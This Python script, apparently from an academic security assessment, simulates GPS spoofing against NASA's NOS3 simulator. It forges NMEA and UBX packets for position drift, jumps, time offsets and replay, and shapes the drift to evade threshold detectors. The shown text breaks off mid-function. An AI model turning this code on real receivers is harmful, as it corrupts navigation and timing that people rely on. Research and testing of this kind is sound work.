#!/usr/bin/env python3
"""
GPS Spoofing & Telemetry Replay Attack Simulation for NOS3
==========================================================

Simulates GPS-data manipulation attacks against a small-satellite mission
running in NASA's NOS3 environment.  The script targets either:

  • the **42 Simulator** GPS hardware-model socket interface, or
  • the **NOS3 truth/telemetry** path (capture → modify → re-inject)

Attack modes
------------
1. gradual_drift   – slowly shift reported lat/lon using a Kalman-style trajectory
2. sudden_jump     – abruptly teleport the reported position (large delta)
3. time_spoof      – inject incorrect GPS time to desynchronise subsystems
4. replay          – capture legitimate telemetry and replay it later (stale data)
5. signal_loss     – simulate GPS signal denial (stop sending valid fixes)
6. ephemeris       – inject manipulated satellite ephemeris parameters
7. sbas_spoof      – inject false SBAS/WAAS correction messages
8. carrier_phase   – simulate meaconing/carrier-phase attack (very low HDOP, high SNR)

NMEA Sentence Types Generated
-------------------------------
  $GPGGA  – Fix and accuracy data (mandatory)
  $GPRMC  – Recommended minimum navigation information
  $GPGSV  – GPS satellites in view
  $GPVTG  – Track made good and ground speed
  $GPGLL  – Geographic position, latitude/longitude

UBX Protocol (u-blox binary) Support
---------------------------------------
  UBX-NAV-PVT    (0x01 0x07) – Position, velocity and time solution (92-byte payload)
  UBX-NAV-STATUS (0x01 0x03) – Receiver navigation status (16-byte payload)
  UBX-CFG-TP5   (0x06 0x31) – Timepulse parameters (for time spoofing)

All modes support --dry-run for safe demonstration without a live NOS3 instance.

Usage
-----
    python3 gps-spoofing.py --mode gradual_drift --duration 60 --dry-run
    python3 gps-spoofing.py --mode sudden_jump --lat 51.4545 --lon -2.5879
    python3 gps-spoofing.py --mode time_spoof --time-offset 3600
    python3 gps-spoofing.py --mode replay --capture-file captured_tlm.bin
    python3 gps-spoofing.py --mode ephemeris --dry-run
    python3 gps-spoofing.py --mode sbas_spoof --dry-run
    python3 gps-spoofing.py --mode carrier_phase --dry-run
    python3 gps-spoofing.py --ubx --mode gradual_drift --dry-run
    python3 gps-spoofing.py --config ../configs/nos3-config.yaml

Author : Shrivatsa Deshpande
Project: MSc Cyber Security – Cybersecurity Assessment of Small Satellites
"""

from __future__ import annotations

import argparse
import json
import logging
import math
import os
import random
import socket
import struct
import sys
import time
try:
    import yaml
except ImportError:
    yaml = None
from dataclasses import asdict, dataclass, field
from datetime import datetime, timezone, timedelta
from enum import Enum
from pathlib import Path
from typing import Optional

# Require Python 3.9+ for str.removesuffix
if sys.version_info < (3, 9):
    raise RuntimeError("Python 3.9 or later is required.")

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

DEFAULT_GPS_HOST = "127.0.0.1"
DEFAULT_GPS_PORT = 4221        # 42 Simulator GPS model interface
DEFAULT_TLM_HOST = "127.0.0.1"
DEFAULT_TLM_PORT = 5011        # COSMOS telemetry port

# Reference position – Bristol, UK (ground-test baseline)
REF_LATITUDE  = 51.4545
REF_LONGITUDE = -2.5879
REF_ALTITUDE  = 400_000.0    # 400 km LEO altitude (metres)

# Earth radius for Haversine
EARTH_RADIUS_M = 6_371_000.0

LOG_FMT  = "%(asctime)s | %(levelname)-8s | %(message)s"
LOG_DATE = "%Y-%m-%dT%H:%M:%S"

# UBX class / message IDs (u-blox M8 protocol spec)
UBX_CLASS_NAV      = 0x01
UBX_MSG_NAV_PVT    = 0x07
UBX_MSG_NAV_STATUS = 0x03
UBX_CLASS_CFG      = 0x06
UBX_MSG_CFG_TP5    = 0x31
UBX_SYNC1          = 0xB5
UBX_SYNC2          = 0x62

# Expected UBX-NAV-PVT payload length per u-blox M8 protocol spec (section 32.19.14)
_UBX_NAV_PVT_PAYLOAD_LEN = 92


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

class SpoofMode(str, Enum):
    GRADUAL_DRIFT = "gradual_drift"
    SUDDEN_JUMP   = "sudden_jump"
    TIME_SPOOF    = "time_spoof"
    REPLAY        = "replay"
    SIGNAL_LOSS   = "signal_loss"
    EPHEMERIS     = "ephemeris"
    SBAS_SPOOF    = "sbas_spoof"
    CARRIER_PHASE = "carrier_phase"


@dataclass
class GPSFix:
    """Represents a single GPS position/time fix."""
    timestamp: str
    latitude: float
    longitude: float
    altitude: float          # metres above WGS84 ellipsoid
    speed_knots: float = 0.0
    course_deg: float = 0.0
    num_satellites: int = 12
    hdop: float = 0.9        # horizontal dilution of precision
    vdop: float = 1.2        # vertical dilution of precision
    fix_quality: int = 1     # 1 = GPS fix, 2 = DGPS, 0 = invalid
    fix_type: int = 3        # 0=no fix, 1=dead reckoning, 2=2D, 3=3D

    def to_dict(self) -> dict:
        return asdict(self)


@dataclass
class SpoofEvent:
    """Structured record of a single spoofing action."""
    timestamp: str
    mode: str
    spoofed_fix: dict
    true_fix: dict
    delta_lat: float
    delta_lon: float
    delta_alt: float
    delta_time_s: float
    drift_rate_m_per_s: float
    nmea_sentences: list[str]
    ubx_packets: list[str]       # hex representations of UBX packets sent
    transmitted: bool
    stride_category: str = "Spoofing"
    detected: bool = False
    detection_method: str = ""
    notes: str = ""

    def to_dict(self) -> dict:
        return asdict(self)


# ---------------------------------------------------------------------------
# UBX Protocol Generator
# ---------------------------------------------------------------------------

class UBXGenerator:
    """Generates u-blox UBX binary protocol packets for GPS receivers."""

    @staticmethod
    def _checksum(msg_class: int, msg_id: int, payload: bytes) -> tuple[int, int]:
        """Fletcher checksum (CK_A, CK_B) per UBX specification."""
        ck_a = ck_b = 0
        for byte in bytes([msg_class, msg_id]) + struct.pack("<H", len(payload)) + payload:
            ck_a = (ck_a + byte) & 0xFF
            ck_b = (ck_b + ck_a) & 0xFF
        return ck_a, ck_b

    @staticmethod
    def _frame(msg_class: int, msg_id: int, payload: bytes) -> bytes:
        """Wrap payload in a full UBX frame: sync + class + id + len + payload + CK."""
        ck_a, ck_b = UBXGenerator._checksum(msg_class, msg_id, payload)
        return (bytes([UBX_SYNC1, UBX_SYNC2, msg_class, msg_id])
                + struct.pack("<H", len(payload))
                + payload
                + bytes([ck_a, ck_b]))

    @classmethod
    def nav_pvt(cls, fix: GPSFix) -> bytes:
        """
        UBX-NAV-PVT (0x01 0x07) — exactly 92-byte payload.
        Position, velocity and time solution per u-blox M8 protocol spec §32.19.14.
        Injects spoofed lat/lon/alt and timestamp into the binary navigation solution.

        Field layout (little-endian):
          Offset  Size  Field
          0       4     iTOW         GPS time of week (ms)
          4       2     year
          6       1     month
          7       1     day
          8       1     hour
          9       1     min
          10      1     sec
          11      1     valid        validity flags (0x07 = date|time|fullyResolved)
          12      4     tAcc         time accuracy (ns)
          16      4     nano         fraction of second (ns)
          20      1     fixType
          21      1     flags
          22      1     flags2
          23      1     numSV
          24      4     lon          (deg × 1e-7, signed)
          28      4     lat          (deg × 1e-7, signed)
          32      4     height       height above ellipsoid (mm)
          36      4     hMSL         height above MSL (mm)
          40      4     hAcc         horizontal accuracy (mm)
          44      4     vAcc         vertical accuracy (mm)
          48      4     velN         NED north velocity (mm/s)
          52      4     velE         NED east velocity (mm/s)
          56      4     velD         NED down velocity (mm/s)
          60      4     gSpeed       ground speed 2D (mm/s)
          64      4     headMot      heading of motion (deg × 1e-5)
          68      4     sAcc         speed accuracy (mm/s)
          72      4     headAcc      heading accuracy (deg × 1e-5)
          76      2     pDOP         position DOP (0.01 scale)
          78      1     flags3
          79      3     reserved1
          82      4     headVeh      heading of vehicle (deg × 1e-5)
          86      2     magDec       magnetic declination (deg × 1e-2)
          88      2     magAcc       mag dec accuracy (deg × 1e-2)
          Total = 90 bytes ... u-blox M8 adds 2 reserved bytes → 92 bytes total
        """
        dt = datetime.fromisoformat(fix.timestamp.removesuffix("Z"))

        payload = struct.pack(
            "<IHBBBBBBIi"    # iTOW(4) year(2) month(1) day(1) hour(1) min(1) sec(1) valid(1) tAcc(4) nano(4)
            "BBBBiiii"       # fixType(1) flags(1) flags2(1) numSV(1) lon(4) lat(4) height(4) hMSL(4)
            "IIiiii"         # hAcc(4) vAcc(4) velN(4) velE(4) velD(4) gSpeed(4)
            "iIIH"           # headMot(4) sAcc(4u) headAcc(4u) pDOP(2)
            "BHH"            # flags3(1) reserved1_a(2) [pad to align]
            "iHH",           # headVeh(4) magDec(2) magAcc(2) → total=90
            # --- iTOW, date/time ---
            int(time.time() * 1000) & 0xFFFFFFFF,
            dt.year, dt.month, dt.day,
            dt.hour, dt.minute, dt.second,
            0b00000111,                              # valid: date|time|fullyResolved
            100,                                     # tAcc (ns)
            0,                                       # nano (fractional second, ns)
            # --- fix ---
            fix.fix_type & 0xFF,
            0b00000001,                              # flags: gnssFixOk
            0,                                       # flags2
            fix.num_satellites & 0xFF,
            # --- position ---
            int(fix.longitude * 1e7),
            int(fix.latitude  * 1e7),
            int(fix.altitude  * 1e3),               # height above ellipsoid (mm)
            int(fix.altitude  * 1e3),               # height above MSL (mm)
            # --- accuracy ---
            500,                                     # hAcc (mm)
            1000,                                    # vAcc (mm)
            # --- velocity ---
            int(fix.speed_knots * 514),             # velN (mm/s)
            0,                                       # velE
            0,                                       # velD
            int(fix.speed_knots * 514),             # gSpeed (mm/s)
            # --- heading + accuracy ---
            int(fix.course_deg * 1e5),              # headMot (deg × 1e-5)
            1000,                                    # sAcc (mm/s)
            1000,                                    # headAcc (deg × 1e-5)
            int(fix.hdop * 100),                    # pDOP (0.01 scale)
            # --- flags3 + 2-byte reserved ---
            0,                                       # flags3
            0,                                       # reserved1 (2 bytes via H)
            # --- vehicle heading + mag ---
            int(fix.course_deg * 1e5),              # headVeh (deg × 1e-5)
            0,                                       # magDec
            0,                                       # magAcc
        )
        # Pad to exactly 92 bytes (u-blox M8 adds 2 reserved bytes at end)
        payload += b"\x00\x00"
        assert len(payload) == _UBX_NAV_PVT_PAYLOAD_LEN, (
            f"UBX-NAV-PVT payload must be {_UBX_NAV_PVT_PAYLOAD_LEN} bytes, "
            f"got {len(payload)}"
        )
        return cls._frame(UBX_CLASS_NAV, UBX_MSG_NAV_PVT, payload)

    @classmethod
    def nav_status(cls, fix: GPSFix) -> bytes:
        """
        UBX-NAV-STATUS (0x01 0x03) — 16-byte payload.
        Receiver navigation status — used to confirm fix type.
        """
        payload = struct.pack(
            "<IBBBBIi",
            int(time.time() * 1000) & 0xFFFFFFFF,  # iTOW
            fix.fix_type & 0xFF,                    # gpsFix
            0b00000001,                              # flags: gpsFixOk
            0,                                       # fixStat
            0,                                       # flags2
            int(time.time() * 1000) & 0xFFFFFFFF,  # ttff (ms)
            0,                                       # msss (ms since startup)
        )
        return cls._frame(UBX_CLASS_NAV, UBX_MSG_NAV_STATUS, payload)

    @classmethod
    def cfg_tp5_time_spoof(cls, offset_ns: int) -> bytes:
        """
        UBX-CFG-TP5 (0x06 0x31) — 32-byte payload.
        Inject a time-pulse configuration that shifts the 1PPS output by
        offset_ns nanoseconds — used for time-spoofing attacks.
        """
        payload = struct.pack(
            "<BBHiIIIIII",
            0,           # tpIdx: timepulse 0
            1,           # version
            0,           # reserved1
            offset_ns,  # antCableDelay (ns) — abused to shift pulse timing
            0,           # rfGroupDelay (ns)
            1000000,     # freqPeriod (Hz or ns)
            1000000,     # freqPeriodLock
            500000,      # pulseLenRatio (ns or 2^-32)
            500000,      # pulseLenRatioLock
            0x77,        # flags: active|lockGnssFreq|lockedOtherSet|isFreq|isLength|align
        )
        return cls._frame(UBX_CLASS_CFG, UBX_MSG_CFG_TP5, payload)

    @classmethod
    def hex_dump(cls, data: bytes) -> str:
        return " ".join(f"{b:02X}" for b in data)


# ---------------------------------------------------------------------------
# NMEA Sentence Generator
# ---------------------------------------------------------------------------

class NMEAGenerator:
    """Generates standard NMEA-0183 sentences with controlled error injection."""

    @staticmethod
    def _parse_timestamp(ts: str) -> datetime:
        # Use removesuffix (Python 3.9+) for safe single-Z stripping
        clean = ts.removesuffix("Z")
        if "+" not in clean and "T" in clean:
            clean += "+00:00"
        try:
            return datetime.fromisoformat(clean)
        except ValueError:
            return datetime.now(timezone.utc)

    @staticmethod
    def _nmea_checksum(sentence: str) -> str:
        cs = 0
        for ch in sentence:
            cs ^= ord(ch)
        return f"{cs:02X}"

    @staticmethod
    def _decimal_to_nmea_lat(dec_deg: float) -> tuple[str, str]:
        hemisphere = "N" if dec_deg >= 0 else "S"
        dec_deg = abs(dec_deg)
        degrees = int(dec_deg)
        minutes = (dec_deg - degrees) * 60
        return f"{degrees:02d}{minutes:07.4f}", hemisphere

    @staticmethod
    def _decimal_to_nmea_lon(dec_deg: float) -> tuple[str, str]:
        hemisphere = "E" if dec_deg >= 0 else "W"
        dec_deg = abs(dec_deg)
        degrees = int(dec_deg)
        minutes = (dec_deg - degrees) * 60
        return f"{degrees:03d}{minutes:07.4f}", hemisphere

    @classmethod
    def gga(cls, fix: GPSFix) -> str:
        """$GPGGA — Fix and accuracy data."""
        dt = cls._parse_timestamp(fix.timestamp)
        time_str = dt.strftime("%H%M%S.00")
        lat_str, lat_dir = cls._decimal_to_nmea_lat(fix.latitude)
        lon_str, lon_dir = cls._decimal_to_nmea_lon(fix.longitude)
        body = (
            f"GPGGA,{time_str},{lat_str},{lat_dir},{lon_str},{lon_dir},"
            f"{fix.fix_quality},{fix.num_satellites:02d},{fix.hdop:.1f},"
            f"{fix.altitude:.1f},M,0.0,M,,"
        )
        return f"${body}*{cls._nmea_checksum(body)}"

    @classmethod
    def rmc(cls, fix: GPSFix) -> str:
        """$GPRMC — Recommended minimum navigation information."""
        dt = cls._parse_timestamp(fix.timestamp)
        time_str = dt.strftime("%H%M%S.00")
        date_str = dt.strftime("%d%m%y")
        lat_str, lat_dir = cls._decimal_to_nmea_lat(fix.latitude)
        lon_str, lon_dir = cls._decimal_to_nmea_lon(fix.longitude)
        status = "A" if fix.fix_quality > 0 else "V"
        body = (
            f"GPRMC,{time_str},{status},{lat_str},{lat_dir},{lon_str},{lon_dir},"
            f"{fix.speed_knots:.1f},{fix.course_deg:.1f},{date_str},,,,"
        )
        return f"${body}*{cls._nmea_checksum(body)}"

    @classmethod
    def vtg(cls, fix: GPSFix) -> str:
        """$GPVTG — Track made good and ground speed over ground."""
        mode = "A" if fix.fix_quality > 0 else "N"
        speed_kph = fix.speed_knots * 1.852
        body = (
            f"GPVTG,{fix.course_deg:.1f},T,,M,"
            f"{fix.speed_knots:.1f},N,{speed_kph:.1f},K,{mode}"
        )
        return f"${body}*{cls._nmea_checksum(body)}"

    @classmethod
    def gll(cls, fix: GPSFix) -> str:
        """$GPGLL — Geographic position, latitude/longitude."""
        dt = cls._parse_timestamp(fix.timestamp)
        time_str = dt.strftime("%H%M%S.00")
        lat_str, lat_dir = cls._decimal_to_nmea_lat(fix.latitude)
        lon_str, lon_dir = cls._decimal_to_nmea_lon(fix.longitude)
        status = "A" if fix.fix_quality > 0 else "V"
        body = f"GPGLL,{lat_str},{lat_dir},{lon_str},{lon_dir},{time_str},{status},A"
        return f"${body}*{cls._nmea_checksum(body)}"

    @classmethod
    def gsv(cls, fix: GPSFix) -> str:
        """$GPGSV — GPS satellites in view (with spoofed high-SNR values).

        High SNR values (45-55 dB) simulate a dominant fake signal that
        would out-compete weak legitimate signals in a GPS receiver's
        tracking loop. For carrier-phase attacks, SNR can exceed 55 dB.
        """
        body = f"GPGSV,1,1,{fix.num_satellites:02d}"
        for prn in range(1, min(fix.num_satellites + 1, 5)):
            elev = random.randint(40, 85)    # high elevation = strong signal
            azim = random.randint(0, 359)
            snr  = random.randint(45, 55)    # artificially high SNR for spoofed satellites
            body += f",{prn:02d},{elev:02d},{azim:03d},{snr:02d}"
        return f"${body}*{cls._nmea_checksum(body)}"

    @classmethod
    def gsv_carrier_phase(cls, fix: GPSFix) -> str:
        """$GPGSV — Carrier-phase attack variant: very high SNR (55-65 dB)."""
        body = f"GPGSV,1,1,{fix.num_satellites:02d}"
        for prn in range(1, min(fix.num_satellites + 1, 5)):
            elev = random.randint(60, 89)    # near-zenith spoofed signal
            azim = random.randint(0, 359)
            snr  = random.randint(55, 65)    # extremely high SNR — unambiguously dominant
            body += f",{prn:02d},{elev:02d},{azim:03d},{snr:02d}"
        return f"${body}*{cls._nmea_checksum(body)}"

    @classmethod
    def all_sentences(cls, fix: GPSFix, carrier_phase: bool = False) -> list[str]:
        """Return the complete set of NMEA sentences for this fix."""
        gsv = cls.gsv_carrier_phase(fix) if carrier_phase else cls.gsv(fix)
        return [cls.gga(fix), cls.rmc(fix), cls.vtg(fix), cls.gll(fix), gsv]


# ---------------------------------------------------------------------------
# Ephemeris Data Generator
# ---------------------------------------------------------------------------

class EphemerisSpoofer:
    """
    Simulates ephemeris data manipulation attacks.
    Injects false orbital parameters for GPS satellites, causing the
    victim receiver to compute incorrect pseudoranges and ultimately
    a corrupted position solution.
    """

    @staticmethod
    def generate_fake_ephemeris(prn: int, target_lat: float, target_lon: float) -> dict:
        """
        Generate a falsified ephemeris record for the given PRN.
        In a real attack, these would be injected at the RTCM / RINEX level.
        Here we generate a structured log record documenting the manipulation.
        """
        return {
            "prn": prn,
            "tle_epoch": datetime.now(timezone.utc).isoformat() + "Z",
            "semi_major_axis_m": 26_559_710 + random.randint(-5000, 5000),
            "eccentricity": round(random.uniform(0.001, 0.02), 6),
            "inclination_deg": round(random.uniform(54.5, 56.5), 4),
            "right_ascension_deg": round(random.uniform(0, 360), 4),
            "argument_of_perigee_deg": round(random.uniform(0, 360), 4),
            "mean_anomaly_deg": round(random.uniform(0, 360), 4),
            "clock_bias_s": round(random.uniform(-1e-4, 1e-4), 9),
            "clock_drift_s_per_s": round(random.uniform(-1e-10, 1e-10), 12),
            "iodc": random.randint(0, 1023),
            "manipulation": {
                "target_lat": target_lat,
                "target_lon": target_lon,
                "notes": (
                    "Orbital parameters modified to bias the receiver's "
                    f"pseudorange computation toward ({target_lat}, {target_lon})"
                ),
            },
        }

    @classmethod
    def spoof_constellation(cls, target_lat: float, target_lon: float,
                            num_prns: int = 8) -> list[dict]:
        """Generate falsified ephemeris for a subset of the GPS constellation."""
        prns = random.sample(range(1, 32), min(num_prns, 31))
        return [cls.generate_fake_ephemeris(prn, target_lat, target_lon) for prn in prns]


# ---------------------------------------------------------------------------
# Spoof Logger
# ---------------------------------------------------------------------------

class SpoofLogger:
    """Writes structured JSON-lines logs for GPS spoofing events."""

    def __init__(self, log_dir: Path, run_id: str):
        self.log_dir = log_dir
        self.log_dir.mkdir(parents=True, exist_ok=True)
        self.run_id  = run_id
        self.log_path = self.log_dir / f"gps_spoof_{run_id}.jsonl"
        self.events: list[SpoofEvent] = []
        self._fh = open(self.log_path, "w", encoding="utf-8")

    def record(self, event: SpoofEvent) -> None:
        self.events.append(event)
        self._fh.write(json.dumps(event.to_dict()) + "\n")
        self._fh.flush()

    def summary(self) -> dict:
        total = len(self.events)
        transmitted = sum(1 for e in self.events if e.transmitted)
        detected = sum(1 for e in self.events if e.detected)
        max_drift = max((abs(e.delta_lat) + abs(e.delta_lon) for e in self.events), default=0)
        avg_drift_rate = 0.0
        if total:
            avg_drift_rate = sum(e.drift_rate_m_per_s for e in self.events) / total
        return {
            "run_id": self.run_id,
            "total_events": total,
            "transmitted": transmitted,
            "detected": detected,
            "detection_rate_pct": round(100 * detected / max(total, 1), 2),
            "max_position_delta_deg": round(max_drift, 6),
            "avg_drift_rate_m_per_s": round(avg_drift_rate, 3),
        }

    def close(self) -> None:
        summary = self.summary()
        self._fh.write(json.dumps({"_summary": summary}) + "\n")
        self._fh.close()
        logging.info("Spoof log written to %s", self.log_path)
        logging.info("Summary: %s", json.dumps(summary, indent=2))

        # Pretty console summary
        print("\n" + "=" * 60)
        print("GPS SPOOFING SUMMARY")
        print("=" * 60)
        for k, v in summary.items():
            print(f"  {k:<35} {v}")
        print("=" * 60 + "\n")


# ---------------------------------------------------------------------------
# GPS Spoofing Attack
# ---------------------------------------------------------------------------

class GPSSpoofingAttack:
    """Orchestrates GPS spoofing scenarios against NOS3."""

    def __init__(
        self,
        gps_host: str = DEFAULT_GPS_HOST,
        gps_port: int = DEFAULT_GPS_PORT,
        tlm_host: str = DEFAULT_TLM_HOST,
        tlm_port: int = DEFAULT_TLM_PORT,
        ref_lat: float = REF_LATITUDE,
        ref_lon: float = REF_LONGITUDE,
        ref_alt: float = REF_ALTITUDE,
        dry_run: bool = True,
        log_dir: Path = Path("../logs"),
        use_ubx: bool = False,
        mitigations: Optional[dict] = None,
    ):
        self.gps_host = gps_host
        self.gps_port = gps_port
        self.tlm_host = tlm_host
        self.tlm_port = tlm_port
        self.ref_lat  = ref_lat
        self.ref_lon  = ref_lon
        self.ref_alt  = ref_alt
        self.dry_run  = dry_run
        self.use_ubx  = use_ubx     # Also send UBX binary packets
        self.mitigations = mitigations or {}

        # Anomaly detection mitigation settings
        anomaly_cfg = self.mitigations.get("anomaly_detection", {})
        self.anomaly_enabled   = anomaly_cfg.get("enabled", False)
        self.pos_delta_thresh  = anomaly_cfg.get("position_delta_threshold_deg", 0.001)

        self.nmea = NMEAGenerator()
        self.ubx  = UBXGenerator()

        run_id = datetime.now(timezone.utc).strftime("%Y%m%d_%H%M%S")
        self.logger = SpoofLogger(log_dir, run_id)

        self._sock: Optional[socket.socket] = None
        if not self.dry_run:
            self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            self._sock.settimeout(2.0)

    # ---- helpers ----

    def _true_fix(self, now: datetime) -> GPSFix:
        return GPSFix(
            timestamp=now.isoformat() + "Z",
            latitude=self.ref_lat,
            longitude=self.ref_lon,
            altitude=self.ref_alt,
        )

    def _haversine_m(self, lat1: float, lon1: float, lat2: float, lon2: float) -> float:
        """Great-circle distance in metres (Haversine formula)."""
        phi1, phi2 = math.radians(lat1), math.radians(lat2)
        dphi = math.radians(lat2 - lat1)
        dlam = math.radians(lon2 - lon1)
        a = math.sin(dphi / 2) ** 2 + math.cos(phi1) * math.cos(phi2) * math.sin(dlam / 2) ** 2
        return EARTH_RADIUS_M * 2 * math.atan2(math.sqrt(a), math.sqrt(1 - a))

    def _kalman_drift(self, step: int, elapsed: float, drift_rate_deg_per_s: float,
                      heading_rad: float) -> tuple[float, float]:
        """
        Simulate a Kalman-filter-style smooth position update.
        Adds small random process noise to make the trajectory look realistic
        rather than perfectly linear, reducing the chance of threshold triggering.
        """
        # Process noise (simulates measurement uncertainty in the spoofed fix)
        noise_lat = random.gauss(0, drift_rate_deg_per_s * 0.05)
        noise_lon = random.gauss(0, drift_rate_deg_per_s * 0.05)
        dlat = drift_rate_deg_per_s * math.cos(heading_rad) * elapsed + noise_lat
        dlon = drift_rate_deg_per_s * math.sin(heading_rad) * elapsed + noise_lon
        return dlat, dlon

    def _transmit_nmea(self, sentences: list[str]) -> bool:
        """Send a list of NMEA sentences to the GPS model socket."""
        if self.dry_run:
            for s in sentences:
                logging.debug("[DRY-RUN] NMEA: %s", s)
            return False
        try:
            for s in sentences:
                self._sock.sendto(s.encode("ascii") + b"\r\n", (self.gps_host, self.gps_port))
            logging.info("[SENT] %d NMEA sentences → %s:%d", len(sentences), self.gps_host, self.gps_port)
            return True
        except OSError as exc:
            logging.warning("NMEA send failed: %s", exc)
            return False

    def _transmit_ubx(self, packets: list[bytes]) -> list[str]:
        """Send UBX binary packets and return hex representations for logging."""
        hex_list = [UBXGenerator.hex_dump(p) for p in packets]
        if self.dry_run:
            for h in hex_list:
                logging.debug("[DRY-RUN] UBX: %s", h)
            return hex_list
        try:
            for pkt in packets:
                self._sock.sendto(pkt, (self.gps_host, self.gps_port))
            logging.info("[SENT] %d UBX packets → %s:%d", len(packets), self.gps_host, self.gps_port)
        except OSError as exc:
            logging.warning("UBX send failed: %s", exc)
        return hex_list

    def _check_anomaly_detection(self, delta_lat: float, delta_lon: float) -> tuple[bool, str]:
        """
        Apply the configured anomaly-detection mitigation.
        Returns (detected, method) based on whether the position delta
        exceeds the configured threshold.
        """
        if not self.anomaly_enabled:
            return False, ""
        delta_total = abs(delta_lat) + abs(delta_lon)
        if delta_total > self.pos_delta_thresh:
            return True, f"delta_threshold ({self.pos_delta_thresh}°)"
        return False, ""

    def _record_and_send(
        self,
        mode: SpoofMode,
        spoofed: GPSFix,
        true: GPSFix,
        dt_s: float = 0.0,
        notes: str = "",
        carrier_phase: bool = False,
    ) -> bool:
        sentences = self.nmea.all_sentences(spoofed, carrier_phase=carrier_phase)
        ubx_pkts  = [self.ubx.nav_pvt(spoofed), self.ubx.nav_status(spoofed)] if self.use_ubx else []

        tx_nmea = self._transmit_nmea(sentences)
        ubx_hex = self._transmit_ubx(ubx_pkts) if ubx_pkts else []

        delta_lat = spoofed.latitude - true.latitude
        delta_lon = spoofed.longitude - true.longitude
        delta_alt = spoofed.altitude - true.altitude
        dist_m    = self._haversine_m(true.latitude, true.longitude,
                                      spoofed.latitude, spoofed.longitude)
        drift_rate = dist_m / max(dt_s, 1.0)

        detected, det_method = self._check_anomaly_detection(delta_lat, delta_lon)

        event = SpoofEvent(
            timestamp=datetime.now(timezone.utc).isoformat() + "Z",
            mode=mode.value,
            spoofed_fix=spoofed.to_dict(),
            true_fix=true.to_dict(),
            delta_lat=round(delta_lat, 7),
            delta_lon=round(delta_lon, 7),
            delta_alt=round(delta_alt, 2),
            delta_time_s=round(dt_s, 2),
            drift_rate_m_per_s=round(drift_rate, 3),
            nmea_sentences=sentences,
            ubx_packets=ubx_hex,
            transmitted=tx_nmea,
            detected=detected,
            detection_method=det_method,
            notes=notes,
        )
        self.logger.record(event)
        if detected:
            logging.info("[DETECTED] Anomaly detection triggered: %s", det_method)
        return tx_nmea

    # ---- attack scenarios ----

    def gradual_drift(self, duration_s: float = 60.0, drift_rate_deg_per_s: float = 0.00001,
                      heading_deg: float = 45.0, interval_s: float = 1.0) -> None:
        """
        Slowly drift reported position along a bearing using a Kalman-style trajectory.
        Adds small process noise to make the drift look like natural measurement variation,
        evading simple delta-threshold detectors.
        """
        logging.info("=== Gradual Drift (Kalman): duration=%.0fs, rate=%.6f°/s, heading=%.0f° ===",
                     duration_s, drift_rate_deg_per_s, heading_deg)

        heading_rad = math.radians(heading_deg)
        t_start = time.monotonic()
        step = 0

        while (elapsed := time.monotonic() - t_start) < duration_s:
            now  = datetime.now(timezone.utc)
            true = self._true_fix(now)
            dlat, dlon = self._kalman_drift(step, elapsed, drift_rate_deg_per_s, heading_rad)

            spoofed = GPSFix(
                timestamp=now.isoformat() + "Z",
                latitude=self.ref_lat + dlat,
                longitude=self.ref_lon + dlon,
                altitude=self.ref_alt + random.gauss(0, 10),  # altitude noise
                speed_knots=round(random.uniform(0, 2), 1),
                course_deg=heading_deg,
                num_satellites=random.randint(9, 14),
                hdop=round(random.uniform(0.7, 1.3), 1),
            )

            dist_m = self._haversine_m(self.ref_lat, self.ref_lon,
                                       spoofed.latitude, spoofed.longitude)
            self._record_and_send(
                SpoofMode.GRADUAL_DRIFT, spoofed, true,
                dt_s=elapsed,
                notes=f"step {step}; cumulative drift {dist_m:.1f}m from true position",
            )
            step += 1
            time.sleep(interval_s)

    def sudden_jump(self, target_lat: float, target_lon: float,
                    target_alt: Optional[float] = None) -> None:
        """
        Abruptly change the reported position in a single packet.
        The large position delta is immediately detectable by a delta-threshold
        anomaly detector, but may succeed against unmonitored systems.
        """
        logging.info("=== Sudden Jump: → (%.4f, %.4f) ===", target_lat, target_lon)
        now  = datetime.now(timezone.utc)
        true = self._true_fix(now)

        spoofed = GPSFix(
            timestamp=now.isoformat() + "Z",
            latitude=target_lat,
            longitude=target_lon,
            altitude=target_alt if target_alt is not None else self.ref_alt,
            num_satellites=random.randint(8, 12),
        )

        dist_m = self._haversine_m(self.ref_lat, self.ref_lon, target_lat, target_lon)
        self._record_and_send(
            SpoofMode.SUDDEN_JUMP, spoofed, true,
            notes=f"abrupt position change; {dist_m/1000:.1f} km from true position",
        )

    def time_spoof(self, offset_seconds: float = 3600.0, duration_s: float = 30.0,
                   interval_s: float = 1.0) -> None:
        """
        Inject GPS fixes with incorrect timestamps and (if UBX enabled)
        a manipulated UBX-CFG-TP5 timepulse configuration.
        Time spoofing desynchronises the onboard clock from the ground station,
        potentially corrupting telemetry timestamps and disrupting scheduled tasks.
        """
        logging.info("=== Time Spoofing: offset=%.0fs, duration=%.0fs ===",
                     offset_seconds, duration_s)

        t_start = time.monotonic()
        step = 0

        while (elapsed := time.monotonic() - t_start) < duration_s:
            now  = datetime.now(timezone.utc)
            true = self._true_fix(now)

            spoofed_time = now + timedelta(seconds=offset_seconds)
            spoofed = GPSFix(
                timestamp=spoofed_time.isoformat() + "Z",
                latitude=self.ref_lat,
                longitude=self.ref_lon,
                altitude=self.ref_alt,
            )

            # Additional UBX-CFG-TP5 packet for time-pulse spoofing
            if self.use_ubx and not self.dry_run:
                tp5_pkt = self.ubx.cfg_tp5_time_spoof(int(offset_seconds * 1e9))
                self._transmit_ubx([tp5_pkt])
            elif self.use_ubx:
                tp5_pkt = self.ubx.cfg_tp5_time_spoof(int(offset_seconds * 1e9))
                logging.debug("[DRY-RUN] UBX-CFG-TP5: %s", UBXGenerator.hex_dump(tp5_pkt))

            self._record_and_send(
                SpoofMode.TIME_SPOOF, spoofed, true,
                dt_s=offset_seconds,
                notes=f"time offset +{offset_seconds:.0f}s; step {step}; GPS epoch shifted",
            )
            step += 1
            time.sleep(interval_s)

    def replay_attack(self, capture_file: Optional[str] = None, duration_s: float = 30.0,
                      interval_s: float = 1.0) -> None:
        """
        Capture legitimate GPS telemetry and replay it later.
        Stale timestamps in the replayed data allow detection via timestamp
        validation, but succeed against receivers without replay protection.
        """
        logging.info("=== Telemetry Replay Attack ===")

        if capture_file and Path(capture_file).exists():
            logging.info("Replaying from file: %s", capture_file)
            with open(capture_file, "r", encoding="utf-8") as f:
                sentences_file = [line.strip() for line in f if line.startswith("$")]
            for i, sentence in enumerate(sentences_file):
                now  = datetime.now(timezone.utc)
                true = self._true_fix(now)
